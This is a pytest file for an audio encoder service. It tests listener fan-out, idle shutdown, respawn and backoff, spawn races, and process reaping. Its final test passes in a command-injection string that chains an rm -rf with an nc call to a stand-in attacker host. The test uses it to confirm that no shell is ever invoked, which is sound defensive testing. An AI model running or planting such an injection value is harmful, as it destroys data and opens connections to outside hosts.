import asyncio
import json
import time
from pathlib import Path

import pytest

import swler.audio.service as audio_module
from swler.audio.service import AudioService, ListenerLimitError
from swler.config import Settings
from swler.radio.events import EventBroadcaster
from tests.audio.fakes import (
    BURST_EXIT,
    IGNORE_TERM,
    SILENT,
    STDERR_SPAM,
    STEADY,
    make_service,
    script_argv,
    wait_for,
)

pytestmark = pytest.mark.anyio


async def test_starts_on_first_listener_and_fans_out():
    service = make_service(script_argv(STEADY))
    assert service.state.state == "stopped"
    assert service._supervisor is None  # nothing runs before the first listener
    async with asyncio.timeout(5.0):
        first = await service.register()
        chunk_a = await first.queue.get()
        second = await service.register()
        chunk_b = await second.queue.get()
    assert chunk_a and chunk_b
    assert service.state.state == "running"
    assert service.state.listeners == 2
    assert service.state.started_at is not None
    await service.stop()


async def test_stalled_listener_bounded_to_newest_chunks():
    service = make_service(script_argv(STEADY), queue_chunks=4)
    async with asyncio.timeout(5.0):
        listener = await service.register()
        await asyncio.sleep(0.5)  # ~100 chunks emitted; listener never reads
        assert listener.queue.qsize() <= 4
        chunks = []
        while not listener.queue.empty():
            chunks.append(listener.queue.get_nowait())
        sequences = [int.from_bytes(c[:4], "big") for c in chunks if c]
        assert 0 < len(sequences) <= 4
        assert sequences == sorted(sequences)
        assert min(sequences) >= 20  # early chunks were dropped: newest kept
    await service.stop()


async def test_listener_limit():
    service = make_service(script_argv(STEADY), max_listeners=2)
    async with asyncio.timeout(5.0):
        await service.register()
        await service.register()
        with pytest.raises(ListenerLimitError):
            await service.register()
    await service.stop()


async def test_idle_stop_reaps_process():
    service = make_service(script_argv(STEADY), idle_stop=0.1)
    async with asyncio.timeout(6.0):
        listener = await service.register()
        await listener.queue.get()
        process = service._process
        await service.unregister(listener)
        await wait_for(lambda: service.state.state == "stopped")
        assert process is not None and process.returncode is not None
        assert service._supervisor is None  # atomic retirement cleared the slot
    await service.stop()


async def test_reregister_during_idle_window_keeps_process():
    service = make_service(script_argv(STEADY), idle_stop=0.3)
    async with asyncio.timeout(6.0):
        first = await service.register()
        await first.queue.get()
        generation = service._generation
        await service.unregister(first)
        await asyncio.sleep(0.05)  # inside the idle window
        second = await service.register()
        assert await second.queue.get()
        await asyncio.sleep(0.4)  # well past the original idle deadline
        assert service.state.state == "running"
        assert service._generation == generation  # same encoder generation
    await service.stop()


async def test_register_during_stop_stays_live():
    service = make_service(script_argv(STEADY), idle_stop=0.05)
    async with asyncio.timeout(8.0):
        first = await service.register()
        await first.queue.get()
        await service.unregister(first)
        await asyncio.sleep(0.06)  # idle stop firing/terminating right now
        second = await service.register()
        chunk = await asyncio.wait_for(second.queue.get(), 3.0)
        assert chunk is not None  # never a sentinel, no deadlock
    await service.stop()


async def test_register_unregister_churn_stays_live():
    service = make_service(script_argv(STEADY), idle_stop=0.02)
    async with asyncio.timeout(15.0):
        for _ in range(8):
            listener = await service.register()
            assert await asyncio.wait_for(listener.queue.get(), 3.0)
            await service.unregister(listener)
            await asyncio.sleep(0.01)
    await service.stop()


async def test_respawn_preserves_held_listener_stream():
    broadcaster = EventBroadcaster()
    events = broadcaster.subscribe()
    service = make_service(script_argv(BURST_EXIT), events=broadcaster)
    received: list[bytes] = []
    async with asyncio.timeout(10.0):
        listener = await service.register()

        async def consume():
            while True:
                chunk = await listener.queue.get()
                assert chunk is not None  # sentinel is shutdown-only
                received.append(chunk)

        task = asyncio.create_task(consume())
        # One run emits 20 chunks; >24 proves data continued after a respawn
        # into the SAME registered queue, without re-registering.
        await wait_for(lambda: len(received) >= 25, timeout=8.0)
        task.cancel()
    audio_events = []
    while not events.empty():
        item = events.get_nowait()
        if item is None:
            break
        name, payload = item
        if name == "audio":
            audio_events.append(json.loads(payload))
    states = [event["state"] for event in audio_events]
    assert "error" in states  # crash was published
    assert states.count("running") >= 2  # ran, crashed, ran again
    # Every transition into running cleared the prior error.
    assert all(
        event["error"] is None for event in audio_events if event["state"] == "running"
    )
    await service.stop()


async def test_spawn_failure_reports_error_and_stops_cleanly():
    service = make_service(["/nonexistent-swler-encoder"])
    async with asyncio.timeout(6.0):
        listener = await service.register()
        await wait_for(lambda: service.state.state == "error")
        assert "failed to start encoder" in (service.state.error or "")
        await service.unregister(listener)
        await wait_for(
            lambda: service._supervisor is None or service._supervisor.done()
        )
        assert service.state.state == "stopped"
    await service.stop()


async def test_first_byte_timeout_becomes_error():
    service = make_service(script_argv(SILENT), first_byte_timeout=0.15)
    async with asyncio.timeout(8.0):
        listener = await service.register()
        await wait_for(lambda: service.state.state == "error")
        assert service.state.error == "encoder produced no data"
        await service.unregister(listener)
    await service.stop()


async def test_stderr_burst_bounded_no_deadlock():
    service = make_service(script_argv(STDERR_SPAM))
    async with asyncio.timeout(10.0):
        listener = await service.register()
        assert await listener.queue.get()
        await asyncio.sleep(0.3)
        assert len(service._stderr_ring) <= 4096
        assert await listener.queue.get()  # pump unaffected by the burst
    await service.stop()


async def test_kill_escalation_for_sigterm_ignorer():
    service = make_service(
        script_argv(IGNORE_TERM), terminate_grace=0.2, idle_stop=0.05
    )
    async with asyncio.timeout(10.0):
        listener = await service.register()
        await listener.queue.get()
        process = service._process
        await service.unregister(listener)
        await wait_for(lambda: service.state.state == "stopped", timeout=8.0)
        assert process is not None and process.returncode is not None
    await service.stop()


async def test_shutdown_sends_sentinels_and_reaps():
    service = make_service(script_argv(STEADY))
    async with asyncio.timeout(8.0):
        first = await service.register()
        second = await service.register()
        await first.queue.get()
        await second.queue.get()
        process = service._process
        await service.stop()

    def last_item(queue):
        item = object()
        while not queue.empty():
            item = queue.get_nowait()
        return item

    assert last_item(first.queue) is None
    assert last_item(second.queue) is None
    assert process is not None and process.returncode is not None
    assert service.state.state == "stopped"
    assert service.state.listeners == 0
    assert service.state.started_at is None


async def test_listener_count_changes_publish_audio_events():
    broadcaster = EventBroadcaster()
    events = broadcaster.subscribe()
    service = make_service(script_argv(STEADY), events=broadcaster)
    async with asyncio.timeout(5.0):
        listener = await service.register()
        await listener.queue.get()
        await service.unregister(listener)
        await service.stop()
    counts, states, running_started = [], [], []
    while not events.empty():
        item = events.get_nowait()
        if item is None:
            break
        name, payload = item
        if name == "audio":
            data = json.loads(payload)
            counts.append(data["listeners"])
            states.append(data["state"])
            if data["state"] == "running":
                running_started.append(data["started_at"])
    assert 1 in counts and 0 in counts  # count changes were published
    assert "running" in states
    assert all(value is not None for value in running_started)
    assert service.state.started_at is None  # stopped -> null


async def test_listener_observer_receives_every_count_transition():
    counts = []
    service = make_service(script_argv(STEADY), listener_observer=counts.append)
    first = await service.register()
    second = await service.register()
    await service.unregister(first)
    await service.unregister(second)
    await service.stop()
    assert counts == [1, 2, 1, 0, 0]


async def test_retirement_race_register_during_supervisor_exit():
    """RA reproduction: supervisor queued on the lock at its exit decision,
    register queued behind it. A listener accepted at the handoff must end up
    with a live supervisor and data — never listeners=1/state=stopped."""
    service = make_service(script_argv(STEADY), idle_stop=30.0)
    async with asyncio.timeout(15.0):
        first = await service.register()
        await first.queue.get()
        process = service._process
        assert process is not None
        await service.unregister(first)  # zero listeners; idle far away
        # Deterministic interleave: hold the lock, kill the process so the
        # supervisor queues on the lock at its post-pump/demand decision,
        # then queue register() behind it and release.
        await service._lock.acquire()
        process.terminate()
        await process.wait()
        await asyncio.sleep(0.1)  # supervisor now blocked on the lock
        register_task = asyncio.create_task(service.register())
        await asyncio.sleep(0.05)  # register queued behind the supervisor
        service._lock.release()
        second = await register_task
        chunk = await asyncio.wait_for(second.queue.get(), 5.0)
        assert chunk is not None
        assert service.state.state == "running"
        assert service.state.listeners == 1
        assert service._supervisor is not None
        assert not service._supervisor.done()
    await service.stop()


async def test_stop_during_spawn_reaps_child(monkeypatch):
    """(a) App stop lands while create_subprocess_exec is in flight: the
    supervisor must notice closing after the spawn returns, reap its own
    child, and let stop() finish — never pump an orphan."""
    entered = asyncio.Event()
    release = asyncio.Event()
    spawned = []
    real_spawn = asyncio.create_subprocess_exec

    async def gated_spawn(*argv, **kwargs):
        entered.set()
        await release.wait()
        process = await real_spawn(*argv, **kwargs)
        spawned.append(process)
        return process

    monkeypatch.setattr(audio_module.asyncio, "create_subprocess_exec", gated_spawn)
    service = make_service(script_argv(STEADY))
    async with asyncio.timeout(10.0):
        await service.register()
        await entered.wait()  # supervisor is inside the spawn call
        stop_task = asyncio.create_task(service.stop())
        await asyncio.sleep(0.05)  # stop captured _process=None, awaits supervisor
        release.set()  # spawn returns now, under _closing
        await stop_task  # must complete; would hang on an orphan pump
    assert spawned and spawned[0].returncode is not None  # child reaped
    assert service.state.state == "stopped"


async def test_unregister_during_spawn_reaps_unneeded_child(monkeypatch):
    """(b) The last listener leaves while a spawn is in flight: the freshly
    spawned child must be reaped and the supervisor must retire — no encoder
    may run with zero demand."""
    entered = asyncio.Event()
    release = asyncio.Event()
    spawned = []
    real_spawn = asyncio.create_subprocess_exec

    async def gated_spawn(*argv, **kwargs):
        entered.set()
        await release.wait()
        process = await real_spawn(*argv, **kwargs)
        spawned.append(process)
        return process

    monkeypatch.setattr(audio_module.asyncio, "create_subprocess_exec", gated_spawn)
    service = make_service(script_argv(STEADY))
    async with asyncio.timeout(10.0):
        listener = await service.register()
        await entered.wait()
        await service.unregister(listener)  # zero demand mid-spawn
        release.set()
        await wait_for(
            lambda: service._supervisor is None or service._supervisor.done()
        )
        assert spawned and spawned[0].returncode is not None  # reaped
        assert service.state.state == "stopped"
    await service.stop()


async def test_idle_during_error_backoff_never_spawns_orphan(monkeypatch):
    """(b) Last listener leaves while the supervisor sits in error backoff
    (_process is None): no later encoder may start with zero demand."""
    spawn_count = 0
    real_spawn = asyncio.create_subprocess_exec

    async def counting_spawn(*argv, **kwargs):
        nonlocal spawn_count
        spawn_count += 1
        return await real_spawn(*argv, **kwargs)

    monkeypatch.setattr(
        audio_module.asyncio, "create_subprocess_exec", counting_spawn
    )
    service = make_service(script_argv(BURST_EXIT), backoff_start=0.6)
    async with asyncio.timeout(10.0):
        listener = await service.register()
        await wait_for(lambda: service.state.state == "error")  # in backoff now
        spawns_before = spawn_count
        await service.unregister(listener)  # zero demand between processes
        await wait_for(
            lambda: service._supervisor is None or service._supervisor.done()
        )
        assert spawn_count == spawns_before  # no post-idle spawn ever happened
        assert service.state.state == "stopped"
    await service.stop()


async def test_register_racing_post_spawn_keeps_child(monkeypatch):
    """A registration racing an in-flight spawn after the previous listener
    left must win safely: the just-spawned child serves it."""
    entered = asyncio.Event()
    release = asyncio.Event()
    spawned = []
    real_spawn = asyncio.create_subprocess_exec

    async def gated_spawn(*argv, **kwargs):
        entered.set()
        await release.wait()
        process = await real_spawn(*argv, **kwargs)
        spawned.append(process)
        return process

    monkeypatch.setattr(audio_module.asyncio, "create_subprocess_exec", gated_spawn)
    service = make_service(script_argv(STEADY))
    async with asyncio.timeout(10.0):
        first = await service.register()
        await entered.wait()
        await service.unregister(first)
        second = await service.register()  # races the in-flight spawn
        release.set()
        chunk = await asyncio.wait_for(second.queue.get(), 5.0)
        assert chunk is not None
        assert spawned and spawned[0].returncode is None  # child kept alive
    await service.stop()


def _timed_spawn(monkeypatch, times):
    real_spawn = asyncio.create_subprocess_exec

    async def spawn(*argv, **kwargs):
        times.append(time.monotonic())
        return await real_spawn(*argv, **kwargs)

    monkeypatch.setattr(audio_module.asyncio, "create_subprocess_exec", spawn)


async def test_first_failure_honors_initial_backoff(monkeypatch):
    """Regression: the register() that starts the supervisor must not leave a
    stale wake that lets the first failure retry immediately (RA measured a
    0.012 s first-to-second spawn delta; ≥ ~0.6 s expected)."""
    times: list[float] = []
    _timed_spawn(monkeypatch, times)
    service = make_service(
        script_argv(BURST_EXIT), backoff_start=0.6, backoff_cap=0.6
    )
    async with asyncio.timeout(10.0):
        listener = await service.register()
        await wait_for(lambda: len(times) >= 2, timeout=8.0)
        delta = times[1] - times[0]
        # CI slack: injected backoff is 0.6 s; a stale-wake burst is ~0.01 s.
        assert delta >= 0.5, f"immediate retry burst: {delta:.3f}s"
        await service.unregister(listener)
    await service.stop()


async def test_unregister_interrupts_error_backoff_promptly():
    service = make_service(
        script_argv(BURST_EXIT), backoff_start=5.0, backoff_cap=5.0
    )
    async with asyncio.timeout(10.0):
        listener = await service.register()
        await wait_for(lambda: service.state.state == "error")
        began = time.monotonic()
        await service.unregister(listener)
        await wait_for(lambda: service._supervisor is None, timeout=2.0)
        assert time.monotonic() - began < 2.0  # far less than the 5 s backoff
        assert service.state.state == "stopped"
    await service.stop()


async def test_stop_interrupts_error_backoff_promptly():
    service = make_service(
        script_argv(BURST_EXIT), backoff_start=5.0, backoff_cap=5.0
    )
    async with asyncio.timeout(10.0):
        await service.register()
        await wait_for(lambda: service.state.state == "error")
        began = time.monotonic()
        await service.stop()
        assert time.monotonic() - began < 2.0
        assert service.state.state == "stopped"


async def test_additional_listener_does_not_cut_failure_backoff(monkeypatch):
    """A 1→2 registration while one listener holds an erroring stream must
    NOT defeat the supervised failure backoff with an immediate respawn."""
    times: list[float] = []
    _timed_spawn(monkeypatch, times)
    service = make_service(
        script_argv(BURST_EXIT), backoff_start=5.0, backoff_cap=5.0
    )
    async with asyncio.timeout(10.0):
        await service.register()  # holds the erroring stream
        await wait_for(lambda: service.state.state == "error")
        assert len(times) == 1
        second = await service.register()  # 1→2 during the 5 s backoff
        assert service.state.listeners == 2  # accepted normally
        await asyncio.sleep(1.2)
        assert len(times) == 1  # no respawn: the backoff kept running
        assert second.queue.empty()
    await service.stop()


async def test_zero_to_one_register_interrupts_spawn_failure_wait():
    """0→1 demand still wakes a supervisor idling at zero demand: after a
    spawn failure with no listeners, a fresh listener gets service promptly
    instead of waiting out the full backoff."""
    service = make_service(
        ["/nonexistent-swler-encoder"], backoff_start=5.0, backoff_cap=5.0
    )
    async with asyncio.timeout(10.0):
        first = await service.register()
        await wait_for(lambda: service.state.state == "error")
        # Drop to zero while the supervisor waits out the failure backoff.
        await service.unregister(first)
        began = time.monotonic()
        await service.register()  # zero→one during the wait
        await wait_for(lambda: service.state.state in ("starting", "error"))
        # The supervisor reacted well before the 5 s backoff expired
        # (retire-and-replace or wake — either way demand is served).
        await wait_for(lambda: service.state.listeners == 1, timeout=2.0)
        assert time.monotonic() - began < 2.0
    await service.stop()


def test_no_shell_and_single_argv_element():
    hostile = "evil; $(rm -rf /tmp/x) | nc attacker 1"
    service = AudioService(
        Settings(audio_source=hostile), EventBroadcaster()
    )
    argv = service._build_argv()
    assert isinstance(argv, list)
    assert argv.count(hostile) == 1  # exactly one argv element, verbatim
    module_source = Path(audio_module.__file__).read_text()
    assert "create_subprocess_shell" not in module_source
    assert "shell=" not in module_source
